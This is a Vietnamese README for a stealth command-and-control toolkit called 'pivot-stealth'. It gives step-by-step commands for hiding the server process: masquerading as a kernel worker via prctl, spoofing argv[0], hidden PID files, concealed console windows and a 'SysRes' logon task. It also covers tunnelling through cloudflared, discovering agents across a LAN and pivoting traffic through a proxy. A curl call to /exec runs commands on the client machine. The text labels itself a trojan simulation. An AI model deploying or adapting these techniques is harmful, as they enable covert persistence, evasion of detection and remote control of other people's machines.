# pivot-stealth — chạy ngầm server.py (Linux hoặc Windows)

Client (agent) là Python thuần — không đổi gì. Chỉ **server** có thể chạy trên Linux hoặc Windows.

## Linux
    ./run.sh start | stop | status
- `setsid` + đóng 3 fd: sống khi terminal/SSH đóng, tty=?
- `PROC_NAME` → `prctl(PR_SET_NAME)` giả `/proc/<pid>/comm`
- `exec -a` giả `argv[0]` (python3 vẫn hiện cùng process)
- `C2_HOST/C2_PORT/PROXY_PORT` mặc định 127.0.0.1:18443 / 18081
- pid ghi `/dev/shm/.s.pid`, `.a.pid`

## Windows
    run-win.bat          (start)
    run-win.bat status
    run-win.bat stop
- `pythonw.exe server.py`: không cửa sổ console
- Server tự gọi `ShowWindow(GetConsoleWindow(), 0)` nếu lỡ chạy bằng `python.exe`
- Không có tương đương `prctl` — tên process là `pythonw.exe`, Task Manager thấy
- Sống sau khi đóng cmd nhờ `start "" /b`; tự chạy khi đăng nhập thì thêm:
    schtasks /create /tn "SysRes" /tr "pythonw C:\path\server.py" /sc onlogon
- Trong Task Manager: `pythonw.exe` ≈ 1 process, thấy rõ nếu soi

## Test trên Google Colab (đã chạy thật, 17:48 17-12)

Colab VM là Linux nhưng **không có port công khai ra Internet** → server phải đi qua tunnel.
`colab_up.py`: chạy `server.py` (setsid + QUIET + PROC_NAME), rồi `cloudflared tunnel --url http://127.0.0.1:18443`.

Kết quả đo trong Colab:
- `ps`: `1653 kworker/0:1 python3 /content/server.py` → prctl chạy được.
- `ss`: 127.0.0.1:18443 và 127.0.0.1:18081 (kworker/0:1).
- Tunnel: `https://<random>.trycloudflare.com` → nối tới 18443.
- Agent chạy ở máy local với `SERVER_URL=https://<tunnel>/` → poll OK.
- `curl -x 127.0.0.1:18081` chạy **trong Colab**: GET 200 577B, CONNECT 200 577B.

Lưu ý:
- DNS máy này bị lọc NXDOMAIN với subdomain trycloudflare → test phải ép IP (dig @8.8.8.8) trong agent.
- Cổng proxy 18081 chỉ nghe 127.0.0.1 trong Colab → muốn curl từ máy khác phải mở tunnel thứ hai, hoặc curl ngay trong Colab.
- Colab free tự disconnect khi idle → runtime xoá, server chết → phải chạy lại `colab_up.py`.

## Tự tìm server khi IP ngẫu nhiên (discover.py)

Không cần biết IP hai máy. `server.py` mặc định giờ bind `0.0.0.0` (C2 18443, proxy 18081) và bật beacon UDP 18444.
`agent.py` đặt `SERVER_URL=auto` → tự tìm trước khi gửi (mặc định không đặt gì là `http://127.0.0.1:18443/`).

Cách tìm: broadcast `C2DISCOVER <TOKEN>` tới 255.255.255.255 + broadcast từng interface → server trả JSON
`{host, c2_port, proxy_port}` (chỉ trả nếu token đúng). Không có trả lời trong 2.5s → quét TCP cổng C2 trong các
subnet nội bộ (cắt /24), xác minh bằng `GET /discover?token=...` (không đụng session agent).

    # máy server (không cần env gì)
    python server.py
    # máy agent (không cần env gì)
    python agent.py
    # máy client (dùng IP server in ra, hoặc chính IP tìm được)
    curl -x http://<IP_SERVER>:18081 http://example.com/

Biến tuỳ chọn: `DISC_PORT` (18444), `C2_PORT`, `PROXY_PORT`. CHỈ hoạt động trong cùng LAN/broadcast.
Khác mạng thật: cần tunnel/rendezvous (cloudflared cho C2; Tailscale để dùng IP `100.x` cho cả hai).

## Điều khiển nhanh (exec) + kịch bản demo
`curl -G "http://<IP_SERVER>:18443/exec" --data-urlencode "token=LAPTOP-TOKEN-999" --data-urlencode "cmd=whoami"` → chạy lệnh trên máy client.
Toàn bộ kịch bản giả lập trojan (autostart + proxy + exec): `KICH_BAN_DEMO.md`.
